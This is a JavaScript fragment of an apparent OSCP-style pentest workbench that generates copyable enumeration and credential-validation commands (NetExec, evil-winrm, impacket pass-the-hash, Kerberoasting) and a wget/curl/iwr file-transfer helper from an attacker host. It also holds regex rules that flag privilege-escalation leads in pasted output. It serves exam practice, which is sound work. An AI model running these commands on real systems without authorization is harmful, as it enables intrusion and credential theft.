 web:{title:'Web enumeration',services:['WEB'],make:(t,c,x)=>{const override=String(x||'').trim().replace(/^https?:\/\//i,'').replace(/\/.*$/,'').replace(/:\d+$/,''),base=override?{...t,host:override}:t,urls=webSurfaceUrls(base,false),ipUrls=webSurfaceUrls(t,true),domain=override||settings.DOMAIN||'domain.local',lines=[];urls.forEach((url,i)=>{let resolved='';if(override&&t?.ip){try{const u=new URL(url),port=u.port||((u.protocol==='https:')?'443':'80');resolved=`curl -ki --resolve ${shQuote(`${u.hostname}:${port}:${t.ip}`)} ${shQuote(url)}`}catch(_){}}lines.push(`whatweb ${shQuote(url)}`,resolved||`curl -ki ${shQuote(url)}`,`feroxbuster -u ${shQuote(url)} -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt`);const ipUrl=ipUrls[i]||url;lines.push(`ffuf -u ${shQuote(ipUrl)} -H ${shQuote('Host: FUZZ.'+domain)} -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt`)});return lines}},

 smb:{title:'SMB validation',services:['SMB'],make:(t,c,x)=>credCommands(t,c,'SMB',[
  `nxc smb {TARGET} -u {U} -p {P}`,
  `nxc smb {TARGET} -u {U} -p {P} --shares`,
  `smbclient -L {SMB_TARGET} -U {UP}`
 ])},
 rpcbind:{title:'RPCbind enumeration',services:['RPCBIND'],make:(t,c,x)=>{const dst=cmdTarget(t),name=safeName(t);return[
  `rpcinfo -p ${dst}`,
  `nmap -n -Pn -p 111 --script rpcinfo -oA ${name}-rpcbind ${dst}`
 ]}},
 msrpc:{title:'MSRPC endpoint mapper',services:['MSRPC'],make:(t,c,x)=>{const dst=cmdTarget(t),name=safeName(t);return[
  `impacket-rpcdump ${dst}`,
  `nmap -n -Pn -p 135 --script msrpc-enum -oA ${name}-msrpc ${dst}`
 ]}},
 nfs:{title:'NFS enumeration',services:['NFS'],make:(t,c,x)=>{const dst=cmdTarget(t),name=safeName(t);return[
  `showmount -e ${dst}`,
  `nmap -n -Pn -p 2049 --script nfs-showmount,nfs-ls,nfs-statfs -oA ${name}-nfs ${dst}`
 ]}},
 winrm:{title:'WinRM validation',services:['WINRM'],make:(t,c,x)=>credCommands(t,c,'WINRM',[
  `nxc winrm {TARGET} -u {U} -p {P}`,
  `evil-winrm -i {TARGET} -u {U} -p {P}`
 ])},
 rdp:{title:'RDP validation',services:['RDP'],make:(t,c,x)=>credCommands(t,c,'RDP',[
  `nxc rdp {TARGET} -u {U} -p {P}`
 ])},
 ssh:{title:'SSH',services:['SSH'],make:(t,c,x)=>credCommands(t,c,'SSH',[
  `ssh {SSH_PORT}{SSH_TARGET}`
 ])},
 mssql:{title:'MSSQL',services:['MSSQL'],make:(t,c,x)=>credCommands(t,c,'MSSQL',[
  `nxc mssql {TARGET} -u {U} -p {P}`,
  `impacket-mssqlclient {MSSQL_TARGET} -windows-auth`
 ])},
 ldap:{title:'LDAP',services:['LDAP'],make:(t,c,x)=>{
  const uri=ldapURIForTarget(t),base=normalizeBaseDN(x||settings.DOMAIN);
  const out=[`ldapsearch -x -H ${uri} -s base namingContexts`];
  if(!c)return out;
  const ident=credentialIdentity(c),type=String(c.type||'password').toLowerCase();
  if(ident.scope==='local'){out.push('# Local SAM credential select hai: LDAP domain identities authenticate karta hai. Iske badle local-auth protocol path use karo.');return out}
  if(ident.scope==='application'){out.push('# Application-scoped credential select hai: ise LDAP/domain password mat samjho.');return out}
  if(type==='ntlm'){out.push('# NTLM hash select hai: simple ldapsearch pass-the-hash use nahi kar sakta. Exact LDAP task ke liye hash-capable AD client use karo ya pehle Kerberos ticket lo.');return out}
  if(type!=='password'){out.push(`# ${type} material select hai: sahi LDAP authentication path ke liye Credential Material Router use karo.`);return out}
  const dom=ident.domain||settings.DOMAIN||'',bind=/\\|@/.test(ident.raw)?ident.raw:(dom?ident.user+'@'+dom:ident.user);
  out.push(`ldapsearch -x -H ${uri} -D ${shQuote(bind)} -W -b ${shQuote(base)} '(objectClass=user)' sAMAccountName`);
  return out;
 }},
 kerberos:{title:'Kerberos',services:['KERBEROS'],make:(t,c,x)=>{
  const rawDc=String(settings.DC_IP||t?.ip||'').trim(),dc=rawDc?shQuote(rawDc):'$DC_IP';
  if(!c){const domain=settings.DOMAIN||'DOMAIN';return [`impacket-GetNPUsers ${shQuote(domain+'/')} -dc-ip ${dc} -usersfile users.txt -no-pass`]}
  const ident=credentialIdentity(c),domain=ident.domain||settings.DOMAIN||'DOMAIN',type=String(c.type||'password').toLowerCase(),user=ident.user,secret=getCredSecret(c);
  if(ident.scope==='local')return ['# Local SAM credential select hai: Kerberos domain principals authenticate karta hai. Iske badle local-auth protocol path use karo.'];
  if(ident.scope==='application')return ['# Application-scoped credential select hai: ise Kerberos/domain password mat samjho.'];
  if(type==='ntlm')return [`impacket-GetUserSPNs ${shQuote(domain+'/'+user)} -hashes :${shQuote(secret)} -dc-ip ${dc} -request`,`impacket-getTGT ${shQuote(domain+'/'+user)} -hashes :${shQuote(secret)} -dc-ip ${dc}`];
  if(type!=='password')return [`# ${type} material select hai: sahi Kerberos proof path ke liye Credential Material Router use karo.`];
  return [`impacket-GetUserSPNs ${shQuote(domain+'/'+user)} -dc-ip ${dc} -request # password interactively prompt hoga; @/: par parser tootne se bachega`,`impacket-GetNPUsers ${shQuote(domain+'/')} -dc-ip ${dc} -usersfile users.txt -no-pass`];
 }},
 transfer:{title:'File transfer helpers',services:['FILE TRANSFER'],make:(t,c,x)=>{const lh=settings.LHOST?String(settings.LHOST):'$LHOST',base='http://'+lh+':8000/file';return[
  `python3 -m http.server 8000 --bind 0.0.0.0`,
  `wget ${shQuote(base)} -O /tmp/file`,
  `curl ${shQuote(base)} -o /tmp/file`,
  `powershell -c ${shQuote('iwr '+base+' -OutFile C:\\Windows\\Temp\\file')}`
 ]}}
};
function safeName(t){return (t.host||t.ip||'target').replace(/[^a-z0-9_-]+/gi,'_')}
function openPorts(t){return (t?.ports||[]).filter(p=>p.proto==='tcp'&&p.state!=='closed').map(p=>p.port).join(',')}
function servicePortNumbers(t,svc){return[...new Set((t?.ports||[]).filter(p=>p.proto==='tcp'&&p.state!=='closed'&&canonicalServiceName(p)===svc).map(p=>+p.port).filter(Boolean))].sort((a,b)=>a-b)}
function servicePortRecord(t,svc,preferred=[]){const rows=(t?.ports||[]).filter(p=>p.proto==='tcp'&&p.state!=='closed'&&canonicalServiceName(p)===svc);for(const port of preferred){const hit=rows.find(p=>+p.port===+port);if(hit)return hit}return rows[0]||null}
function serviceTLSHint(p){if(!p)return false;const text=`${p.service||''} ${p.product||''} ${p.version||''} ${p.extra||''}`.toLowerCase();return +p.port===5986||+p.port===443||+p.port===8443||/https|ssl|tls/.test(text)}
function ldapURIForTarget(t){const host=String(t?.ip||settings.DC_IP||'').trim();if(!host)return'$LDAP_URI';const p=servicePortRecord(t,'LDAP',[389,636,3268,3269]),port=+p?.port||389,tls=port===636||port===3269||serviceTLSHint(p),scheme=tls?'ldaps':'ldap',defaultPort=(scheme==='ldap'?389:636),suffix=port===defaultPort?'':`:${port}`;return shQuote(`${scheme}://${host}${suffix}`)}
function webSurfaceUrls(t,useIp=false){
 const host=String(useIp?(t?.ip||''):(t?.host||t?.ip||'')).trim()||'$TARGET',ports=(t?.ports||[]).filter(p=>p.proto==='tcp'&&p.state!=='closed'&&canonicalServiceName(p)==='WEB');
 if(!ports.length)return[`http://${host}/`];
 const seen=new Set(),out=[];for(const p of ports){const text=`${p.service||''} ${p.product||''} ${p.extra||''}`.toLowerCase(),port=+p.port,https=port===443||port===8443||/https|ssl/.test(text),scheme=https?'https':'http',suffix=(scheme==='http'&&port===80)||(scheme==='https'&&port===443)?'':`:${port}`,url=`${scheme}://${host}${suffix}/`;if(!seen.has(url)){seen.add(url);out.push(url)}}return out.slice(0,6)
}
function getCredSecret(c){return sessionCredentialSecrets[c.id]||c.secret||'PASSWORD'}
// Normalize the identity once. The credential UI accepts user, DOMAIN\\user or user@domain;
// command generation must not accidentally turn a qualified identity into domain/DOMAIN\\user.
function credentialIdentity(c){const raw=String(c?.user||'').trim();let user=raw||'USER',domain=String(settings.DOMAIN||'').trim();if(raw.includes('\\')){const i=raw.indexOf('\\'),d=raw.slice(0,i).trim(),u=raw.slice(i+1).trim();if(d)domain=d;if(u)user=u}else if(raw.includes('@')){const i=raw.lastIndexOf('@'),u=raw.slice(0,i).trim(),d=raw.slice(i+1).trim();if(u)user=u;if(d)domain=d}return{raw,user:user||'USER',domain,scope:String(c?.scope||'domain').toLowerCase()}}
// POSIX-shell quote dynamic values before placing them in copyable commands. This
// prevents spaces, $, !, quotes, semicolons and other credential characters from
// changing the command the user intended to run.
function shQuote(v){const s=String(v??'');return "'"+s.replaceAll("'","'\"'\"'")+"'"}
function cmdTarget(t,fallback='$TARGET'){const v=String(t?.ip||'').trim();return v?shQuote(v):fallback}
function credCommands(t,c,svc,lines){
 if(!c)return [`# ${svc} ke liye ek credential select karo`];
 const ident=credentialIdentity(c),user=ident.user,domain=ident.domain||'DOMAIN',scope=ident.scope,secret=getCredSecret(c),type=String(c.type||'password').toLowerCase(),rawTarget=String(t?.ip||'').trim(),target=rawTarget?shQuote(rawTarget):'$TARGET';
 if(scope==='application')return [`# Application-scoped credential select hai: ise ${svc} me OS/domain password ki tarah mat failao. Ise sirf usi application/protocol ke saath use karo jisne ise diya hai, jab tak credential reuse alag se validate na kar lo.`];
 const u=shQuote(user),p=shQuote(secret),domainArg=(scope==='domain'&&ident.domain)?` -d ${shQuote(ident.domain)}`:'',localArg=scope==='local'?' --local-auth':'',nxcScope=localArg||domainArg;
 const smbUser=scope==='domain'&&ident.domain?ident.domain+'\\'+user:user,up=shQuote(smbUser+'%'+secret),mssql=rawTarget?shQuote((scope==='domain'&&ident.domain?ident.domain+'/':'')+user+':'+secret+'@'+rawTarget):'$MSSQL_TARGET',sshTarget=rawTarget?shQuote(user+'@'+rawTarget):'$SSH_TARGET',sshPort=servicePortNumbers(t,'SSH')[0]||22,sshPortArg=sshPort!==22?` -p ${sshPort}`:'',smbTarget=rawTarget?shQuote('//'+rawTarget):'//$TARGET';
 const winrmRec=servicePortRecord(t,'WINRM',[5985,5986]),winrmPort=+winrmRec?.port||5985,winrmTLS=serviceTLSHint(winrmRec),winrmCustom=!!winrmRec&&(!(servicePortNumbers(t,'WINRM').includes(5985)&&servicePortNumbers(t,'WINRM').includes(5986))),winrmNxc=winrmCustom?` --port ${winrmPort} --check-proto ${winrmTLS?'https':'http'}`:'',winrmEvil=`${winrmTLS?' -S':''}${winrmPort!==5985?` -P ${winrmPort}`:''}`;
 const rdpPort=servicePortNumbers(t,'RDP')[0]||3389,rdpNxc=rdpPort!==3389?` --port ${rdpPort}`:'';
 const mssqlPort=servicePortNumbers(t,'MSSQL')[0]||1433,mssqlNxc=mssqlPort!==1433?` --port ${mssqlPort}`:'',mssqlImp=mssqlPort!==1433?` -port ${mssqlPort}`:'';
 // Route NT hashes to pass-the-hash flags instead of silently treating them as passwords.
 // Unsupported material types are stopped here so the builder cannot emit a plausible-but-wrong command.
 if(type==='ntlm'){
  const h=shQuote(secret),impacketTarget=rawTarget?shQuote((scope==='domain'&&ident.domain?ident.domain+'/':'')+user+'@'+rawTarget):'$IMPACKET_TARGET';
  if(svc==='SMB')return [`nxc smb ${target} -u ${u} -H ${h}${nxcScope}`,`nxc smb ${target} -u ${u} -H ${h} --shares${nxcScope}`,`smbclient -L ${smbTarget} -U ${shQuote(smbUser+'%'+secret)} --pw-nt-hash`];
  if(svc==='WINRM')return [`nxc winrm ${target}${winrmNxc} -u ${u} -H ${h}${nxcScope}`,`evil-winrm -i ${target} -u ${u} -H ${h}${winrmEvil}`];
  if(svc==='RDP')return [`nxc rdp ${target}${rdpNxc} -u ${u} -H ${h}${nxcScope}`];
  if(svc==='MSSQL'){const out=[`nxc mssql ${target}${mssqlNxc} -u ${u} -H ${h}${nxcScope}`];if(scope==='domain')out.push(`impacket-mssqlclient${mssqlImp} ${impacketTarget} -hashes :${h} -windows-auth`);else out.push('# Local MSSQL Windows auth: upar NetExec --local-auth se validate karo; doosra client use karne se pehle HOSTNAME/user saaf taur par qualify karo.');return out}
  if(svc==='LDAP')return [scope==='local'?'# Local SAM credential select hai: LDAP/Kerberos domain services hain. Is credential ko iske badle local protocols par validate karo.':'# NTLM hash select hai: simple ldapsearch -w pass-the-hash use nahi kar sakta. Exact LDAP task ke liye hash-capable AD client use karo, ya pehle Kerberos ticket lo.'];
  return [`# ${svc}: NTLM hash select hai. Use karne se pehle confirm karo ki ye client/protocol pass-the-hash support karta hai.`];
 }
 // Never reinterpret bearer tokens, tickets, certificates or keys as passwords.
 // A plausible-looking command with the wrong credential material wastes more exam time than no command.
 if(type==='ssh key'){
  if(svc==='SSH')return [`# SSH key select hai: Credential Material Router aur asal key FILE ka path use karo, jaise ssh -i /path/to/key${sshPortArg} ${sshTarget}. Saved secret/note kabhi path ki jagah insert nahi hota.`];
  return [`# SSH key select hai: ${svc} SSH private key use nahi karta. Credential Material Router use karo.`];
 }
 if(type==='ccache')return [`# ccache select hai: KRB5CCNAME ko asal ticket-cache FILE par export karo aur Kerberos-capable client use karo (-k / -no-pass, jo sahi ho). Credential Material Router use karo.`];
 if(type==='certificate')return [`# certificate select hai: certificate authentication / ticket lene ke liye Credential Material Router use karo; certificate material ko password flag par mat do.`];
 if(type==='token')return [`# token select hai: bearer/application tokens aam OS passwords nahi hote. Token sirf usi application/protocol ke saath use karo jisne ise diya hai; Credential Material Router dekho.`];
 if(type!=='password')return [`# ${type} material select hai: ye ${svc} template password ya supported NTLM material expect karta hai. Credential Material Router use karo.`];
 if(scope==='local'&&(svc==='LDAP'||svc==='KERBEROS'))return [`# Local SAM credential select hai: ${svc} ek domain-authentication path hai. Jo sahi ho SMB/WinRM/RDP/MSSQL/SSH use karo, ya scope sirf tab badlo jab prove ho jaye ki identity domain account bhi hai.`];
 if(svc==='WINRM')return [`nxc winrm ${target}${winrmNxc} -u ${u} -p ${p}${nxcScope}`,`evil-winrm -i ${target} -u ${u} -p ${p}${winrmEvil}`];
 if(svc==='RDP')return [`nxc rdp ${target}${rdpNxc} -u ${u} -p ${p}${nxcScope}`];
 if(svc==='MSSQL'){const out=[`nxc mssql ${target}${mssqlNxc} -u ${u} -p ${p}${nxcScope}`];if(scope==='domain'&&rawTarget)out.push(`impacket-mssqlclient${mssqlImp} ${shQuote((ident.domain?ident.domain+'/':'')+user+'@'+rawTarget)} -windows-auth # password interactively prompt hoga`);else if(scope==='local')out.push('# Local MSSQL Windows auth: upar NetExec --local-auth se validate karo; doosre client se pehle HOSTNAME/user saaf taur par qualify karo.');else out.push('# Impacket client use karne se pehle ek concrete MSSQL target set karo.');return out}
 return lines.map(x=>x.replaceAll('{MSSQL_TARGET}',mssql).replaceAll('{SSH_PORT}',sshPort!==22?`-p ${sshPort} `:'').replaceAll('{SSH_TARGET}',sshTarget).replaceAll('{SMB_TARGET}',smbTarget).replaceAll('{TARGET}',target).replaceAll('{UP}',up).replaceAll('{U}',u).replaceAll('{P}',p)).map(x=>/^nxc\s/i.test(x)?x+nxcScope:x);
}
function domainDN(d){return d?d.split('.').filter(Boolean).map(x=>'DC='+x).join(','):'DC=domain,DC=local'}
function normalizeBaseDN(v){const s=String(v||'').trim();if(!s)return domainDN(settings.DOMAIN);return /(?:^|,)\s*(?:DC|OU|CN)=/i.test(s)?s:domainDN(s.replace(/^@/,''))}
function templateMatches(k,svc){return V8_CMD_TEMPLATES[k].services.includes(svc)}
async function copyBuiltCommandsSafely(){
 const text=$('#builtCommands').textContent||'';
 const result=lintCommand(text);
 const blockers=result.issues.filter(i=>i.sev==='block');
 if(blockers.length){
  const names=blockers.map(i=>i.title).join(' · ');
  const inline=$('#cmdGuardInline');if(inline)inline.innerHTML=guardIssuesHTML(result);
  toast(`Copy blocked — pehle ${blockers.length} guard issues theek karo${blockers.length===1?'':'s'}: ${names}`);
  return;
 }
 const warnings=result.issues.filter(i=>i.sev==='warn');
 if(warnings.length){
  const ok=confirm('Guard warning(s):\n\n'+warnings.map(i=>'• '+i.title+': '+i.why).join('\n')+'\n\nPhir bhi ye commands copy karun?');
  if(!ok){toast('Copy cancel ho gaya — guard warnings review karo');return;}
 }
 const _ok=await copyText(text);setCopyStatus($('#copyBuiltCommands'),_ok,'Guard check ho gaya — commands copy ho gaye','Browser ne copy block kiya');toast(_ok?'Guard check ho gaya — commands copy ho gaye':'Browser ne copy block kiya');
}

/* Cockpit/workspace timeline integration. */


/* Patch status changes into timeline. */
['wsRole','wsStage','wsConfidence'].forEach(id=>{
 const el=$('#'+id),old=el.onchange;
 el.onchange=()=>{const t=activeTarget(),before=t?{role:t.role,stage:t.stage,confidence:t.confidence}:null;old&&old();const after=activeTarget();if(after&&before){const val=id==='wsRole'?after.role:id==='wsStage'?after.stage:after.confidence;const prev=id==='wsRole'?before.role:id==='wsStage'?before.stage:before.confidence;if(val!==prev){logEvent(after,'state',`${id.replace('ws','')}: ${prev} → ${val}`);saveTargets();renderTimeline(after)}}};
});

/* Exam board shortcut */
function renderAllV8(){renderAllV7();renderScanPreview();}
const v8Switch=switchView;
switchView=function(id){v8Switch(id);if(id==='intakeView')renderScanPreview();};

/* ===== V9 Output Analyzer / Evidence Vault / Recovery ===== */
window.__OSCP_CORE_STAGE__='v9';
let evidenceVault=safeStoredArray(STORE+'evidenceVault');
let analyzerDetections=[];
let autosnapshots=safeStoredArray(STORE+'autosnapshots');
let v9Dirty=false;
let lastSnapshotAt=+(safeStoreGet(STORE+'lastSnapshotAt','0')||0);

const OUTPUT_RULES=[
 {id:'seimp',level:'high',title:'SeImpersonatePrivilege enabled hai',tag:'[WIN:SEIMPERSONATE]',signal:'seimp',confidence:'high',re:/SeImpersonatePrivilege[^\r\n]*Enabled/i,why:'Strong Windows token-impersonation lead hai. Technique chunne se pehle exact build, service context aur compatible primitive validate karo.'},
 {id:'seassign',level:'high',title:'SeAssignPrimaryTokenPrivilege enabled hai',tag:'[WIN:SEIMPERSONATE]',signal:'seimp',confidence:'high',re:/SeAssignPrimaryTokenPrivilege[^\r\n]*Enabled/i,why:'Token-creation/assignment privilege hai; exact compatible path validate karo.'},
 {id:'sebackup',level:'high',title:'SeBackupPrivilege enabled hai',tag:'[WIN:BACKUP]',signal:null,confidence:'high',re:/SeBackupPrivilege[^\r\n]*Enabled/i,why:'Protected-file read ho sakta hai. Iska matlab SYSTEM mil gaya, aisa nahi hai; file-read path validate karo.'},
 {id:'serestore',level:'warn',title:'SeRestorePrivilege enabled hai',tag:'[WIN:PRIV]',signal:null,confidence:'prereq',re:/SeRestorePrivilege[^\r\n]*Enabled/i,why:'Ek sensitive Windows privilege enabled hai. Aage badhne se pehle exact write/restore semantics validate karo.'},
 {id:'sedebug',level:'warn',title:'SeDebugPrivilege enabled hai',tag:'[WIN:PRIV]',signal:null,confidence:'prereq',re:/SeDebugPrivilege[^\r\n]*Enabled/i,why:'Debug access powerful ho sakta hai, lekin context aur accessible privileged processes phir bhi matter karte hain.'},
 {id:'system',level:'high',title:'SYSTEM shell confirm ho gaya',tag:'[EVIDENCE:PACKET]',signal:null,confidence:'exploited',re:/NT AUTHORITY\\SYSTEM/i,why:'Pasted output me saaf NT AUTHORITY\\SYSTEM hai. Random privesc chalate rehne ke bajaye proof/evidence par jao.' ,status:'privesc'},
 {id:'root',level:'high',title:'root identity confirm ho gayi',tag:'[EVIDENCE:PACKET]',signal:null,confidence:'exploited',re:/uid=0\(root\)/i,why:'Paste kiya gaya id output effective root identity confirm karta hai. Ab proof/evidence par jao.',status:'privesc'},
 {id:'sudo-nopass',level:'high',title:'sudo NOPASSWD entry mili',tag:'[LINUX:SUDO]',signal:'sudo',confidence:'high',re:/NOPASSWD\s*:/i,why:'Sudo rule direct high-signal path de sakti hai. Exact binary, allowed args, environment aur controllable dependencies validate karo.'},
 {id:'sudo-setenv',level:'warn',title:'sudo SETENV mila',tag:'[LINUX:SUDO]',signal:'sudo',confidence:'prereq',re:/\bSETENV\b/i,why:'Allowed sudo command ke liye environment preserve/control hona matter kar sakta hai. Check karo ki kaun se variables sach me privileged execution tak pahunchte hain.'},
 {id:'cap-setuid',level:'high',title:'cap_setuid capability mili',tag:'[LINUX:CAPABILITIES]',signal:null,confidence:'high',re:/cap_setuid/i,why:'File capability UID manipulation de sakti hai — ye exact binary aur effective/permitted capability flags par depend karti hai.'},
 {id:'cap-dac',level:'warn',title:'DAC-bypass capability mili',tag:'[LINUX:CAPABILITIES]',signal:null,confidence:'prereq',re:/cap_dac_(?:read_search|override)/i,why:'Protected-file access mil sakta hai. Ise privesc samajhne se pehle exact binary semantics validate karo.'},
 {id:'docker-group',level:'warn',title:'docker group membership mili',tag:'[LINUX:CONTAINER]',signal:'container',confidence:'prereq',re:/(?:groups=.*\bdocker\b|\bdocker\b.*\bgroup\b|\bGroups\b[^\r\n]*\bdocker\b)/i,why:'Sirf container tooling kaafi nahi hai; socket access, host mounts ya dusra host-resource control validate karo.'},
 {id:'lxd-group',level:'warn',title:'lxd/lxc group membership mili',tag:'[LINUX:CONTAINER]',signal:'container',confidence:'prereq',re:/(?:groups=.*\b(?:lxd|lxc)\b|\bGroups\b[^\r\n]*\b(?:lxd|lxc)\b)/i,why:'Asli container management permissions aur host-resource exposure validate karo.'},
 {id:'pwned',level:'high',title:'Administrative-capable NetExec result mila',tag:'[AD:LATERAL]',signal:'creds',confidence:'high',re:/Pwn3d!/i,why:'Output administrative-capable access dikha raha hai. Credential context record karo aur intended remote-execution/lateral path validate karo.'},
 {id:'nxc-valid',level:'warn',title:'NetExec output me authentication successful lag raha hai',tag:'[CREDS:FANOUT]',signal:'creds',confidence:'prereq',re:/\[\+\][^\r\n]*(?:SMB|WINRM|RDP|MSSQL|LDAP)[^\r\n]*(?::|\s)(?!.*Pwn3d)/i,why:'Authentication successful lag raha hai. Authorization/admin capability alag se assess karo.'},
 {id:'krb-skew',level:'err',title:'Kerberos clock-skew error mila',tag:'[ERROR:KRB_SKEW]',signal:null,confidence:'unconfirmed',re:/KRB_AP_ERR_SKEW|clock skew/i,why:'Attack technique debug karne se pehle DC/DNS/time alignment theek karo.'},
 {id:'kdc-preauth',level:'err',title:'Kerberos pre-authentication failure mila',tag:'[AD:KERBEROS]',signal:null,confidence:'unconfirmed',re:/KDC_ERR_PREAUTH_FAILED/i,why:'Attack path badalne se pehle exact principal/domain aur authentication material check karo.'},
 {id:'no-kdc',level:'err',title:'KDC se contact nahi ho raha',tag:'[AD:KERBEROS]',signal:null,confidence:'unconfirmed',re:/Cannot contact any KDC|cannot find KDC/i,why:'Pehle DNS, DC hostname, routing aur port 88 validate karo.'},
 {id:'krb-preauth-required',level:'warn',title:'Kerberos PREAUTH_REQUIRED mila — ye identity signal hai, roastability nahi',tag:'[AD:KERBEROS]',signal:null,confidence:'unconfirmed',re:/KDC_ERR_PREAUTH_REQUIRED/i,why:'KDC normal pre-authentication maang raha hai — isse aam taur par principal ka hona confirm hota hai. Jab tak hash material sach me na mile, ise AS-REP roastable mat kaho.'},
 {id:'krb-spn-unknown',level:'warn',title:'Kerberos service principal / target name error mila',tag:'[AD:KERBEROS]',signal:null,confidence:'unconfirmed',re:/KDC_ERR_S_PRINCIPAL_UNKNOWN|server not found in kerberos database/i,why:'Known credential badalne se pehle service SPN, FQDN, DNS mapping aur asli target host verify karo.'},
 {id:'krb-modified',level:'warn',title:'Kerberos ticket/service identity mismatch mila',tag:'[AD:KERBEROS]',signal:null,confidence:'unconfirmed',re:/KRB_AP_ERR_MODIFIED|message stream modified/i,why:'Credential badalne se pehle target FQDN/SPN, DNS, stale ticket context aur duplicate service identity check karo.'},
 {id:'rubeus-asrep-material',level:'high',title:'AS-REP roast hash material mila hai',tag:'[AD:KERBEROS]',signal:null,confidence:'high',re:/\$krb5asrep\$(?:17|18|23)\$/i,why:'Asli AS-REP hash material mila hai. Ise exact save karo, offline crack tabhi karo jab justified ho, aur ise PREAUTH_REQUIRED se confuse mat karo.'},
 {id:'rubeus-tgs-material',level:'high',title:'Kerberoast TGS hash material mila hai',tag:'[AD:KERBEROS]',signal:null,confidence:'high',re:/\$krb5tgs\$(?:17|18|23)\$/i,why:'Asli service-ticket hash material mila hai. Service account/SPN record karo aur offline crack tabhi karo jab worthwhile ho.'},
 {id:'rubeus-ptt-success',level:'high',title:'Rubeus ticket import success mila',tag:'[AD:KERBEROS]',signal:null,confidence:'high',re:/Ticket successfully imported|successfully imported (?:the )?ticket/i,why:'Ticket Windows logon session me import ho gaya. klist se verify karo, phir sirf wahi exact service/FQDN test karo jiske liye ticket hai.'},
 {id:'smb-logon',level:'err',title:'SMB logon failure mila',tag:'[ERROR:SMB]',signal:null,confidence:'unconfirmed',re:/STATUS_LOGON_FAILURE|NT_STATUS_LOGON_FAILURE/i,why:'Account/domain/secret format phir check karo. Ye authentication failure hai — isse ye sabit nahi hota ki service kaam ki nahi hai.'},
 {id:'smb-denied',level:'warn',title:'SMB access denied mila',tag:'[ERROR:SMB]',signal:null,confidence:'unconfirmed',re:/STATUS_ACCESS_DENIED|NT_STATUS_ACCESS_DENIED/i,why:'Authentication ho gaya hoga, lekin authorization fail ho gaya. Dono ko alag-alag check karo.'},
 {id:'http403',level:'warn',title:'HTTP 403 mila',tag:'[ERROR:403]',signal:'web',confidence:'unconfirmed',re:/HTTP\/(?:1\.[01]|2)\s+403|403 Forbidden/i,why:'Resource ho sakta hai. Dead content maan lene ke badle vhost, auth context, method, path normalization aur backend differences validate karo.'},
 {id:'alwaysinstall',level:'high',title:'AlwaysInstallElevated indicators mile',tag:'[WIN:REGISTRY]',signal:null,confidence:'prereq',test:t=>(t.match(/AlwaysInstallElevated/gi)||[]).length>=2&&((t.match(/0x1/gi)||[]).length>=2),why:'Dono policy locations pasted output me dikh rahi hain. Inhe path samajhne se pehle verify karo ki current target par dono sach me 1 set hain.'},
 {id:'nmap',level:'warn',title:'Nmap output mila — Scan Intake use karo',tag:'[SERVICE:UNKNOWN]',signal:null,confidence:'unconfirmed',re:/Nmap scan report for|<nmaprun\b|Ports:\s+\d+\/open\//i,why:'App Scan Intake me Nmap output ko theek se parse kar sakti hai. Ise generic finding banane ke bajaye wahan import karo.',skipApply:true}
];

function excerptFor(text,rule){
 const re=rule.re;if(!re)return text.slice(0,180);
 const m=text.match(re);if(!m)return text.slice(0,180);
 const i=Math.max(0,(m.index||0)-90),j=Math.min(text.length,(m.index||0)+m[0].length+120);
 return text.slice(i,j).replace(/\r/g,'').trim();
}
function analyzeText(text){
 const found=[];
 for(const r of OUTPUT_RULES){
  const hit=r.test?r.test(text):(r.re&&r.re.test(text));
  if(hit)found.push({...r,excerpt:excerptFor(text,r),selected:!r.skipApply});
 }
 return found;
}
function renderAnalyzer(){
 const root=$('#analyzerResults'),stats=$('#analyzerStats');if(!root)return;
 stats.textContent=analyzerDetections.length?`${analyzerDetections.length} deterministic pattern(s) mile`:'Kuch detect nahi hua.';
 $('#applyAllDetections').disabled=!analyzerDetections.some(x=>x.selected&&!x.skipApply);
 root.innerHTML=analyzerDetections.length?analyzerDetections.map((d,i)=>`<div class="detectCard ${d.level}"><div class="row" style="justify-content:space-between"><div><label><input class="detectSelect" data-di="${i}" type="checkbox" ${d.selected&&!d.skipApply?'checked':''} ${d.skipApply?'disabled':''}> <span class="detectTitle">${esc(d.title)}</span></label><div class="chips" style="margin-top:5px"><span class="chip">${esc(d.tag)}</span>${d.signal?`<span class="chip">signal:${esc(d.signal)}</span>`:''}<span class="chip">${esc(confLabel(d.confidence))}</span></div></div><button class="btn analyzerOpenTag" data-tag="${esc(d.tag)}">Tag kholo</button></div><div class="detectReason">${esc(d.why)}</div><div class="detectExcerpt">${esc(d.excerpt)}</div></div>`).join(''):'<div class="muted">Koi known high-signal pattern nahi mila. Iska matlab ye nahi hai ki output important nahi hai; full reference/search manually use karo.</div>';
 $$('.detectSelect').forEach(x=>x.onchange=()=>{analyzerDetections[+x.dataset.di].selected=x.checked;renderAnalyzer()});
 $$('.analyzerOpenTag').forEach(b=>b.onclick=()=>{$('#globalSearch').value=b.dataset.tag;switchView('searchView');renderSearch(b.dataset.tag)});
}
function renderAnalyzerTarget(){
 const s=$('#analyzerTarget');if(!s)return;s.innerHTML=targets.map(t=>`<option value="${esc(t.id)}">${esc(targetLabel(t))}</option>`).join('')||'<option value="">Koi target nahi</option>';s.value=activeTargetId||targets[0]?.id||'';
}
$('#analyzeOutput').onclick=()=>{analyzerDetections=analyzeText($('#analyzerInput').value);renderAnalyzer()};
$('#clearAnalyzer').onclick=()=>{$('#analyzerInput').value='';analyzerDetections=[];renderAnalyzer()};
$('#analyzerTarget').onchange=e=>setActiveTarget(e.target.value);
$('#applyAllDetections').onclick=()=>{
 const t=targets.find(x=>x.id===$('#analyzerTarget').value)||activeTarget();if(!t){alert('Pehle target add/select karo.');return}
 const selected=analyzerDetections.filter(d=>d.selected&&!d.skipApply);let added=0;
 selected.forEach(d=>{
   if(d.signal&&!hasSignal(t,d.signal))t.signals.push(d.signal);
   if(d.status==='privesc'){t.status.privesc=true;t.stage='evidence';t.confidence='exploited'}
   if(!t.findings.some(f=>f.title===d.title)){t.findings.push({title:d.title,tag:d.tag,confidence:d.confidence,created:Date.now(),source:'output-analyzer'});added++}
 });
 if(selected.length){logEvent(t,'analysis',`Output Analyzer ne apply kiye ${selected.length} detection(s): ${selected.map(x=>x.title).join('; ')}`);saveTargets();renderWorkspace();renderAnalyzer();toast(`${selected.length} detection apply hue, ${added} nayi finding bani`)};
};

/* Evidence Vault: metadata + hash only */
function saveVault(){safeStoreSet(STORE+'evidenceVault',JSON.stringify(evidenceVault));v9Dirty=true;renderVault();renderReportEvidenceManifest();renderSessionHealth()}
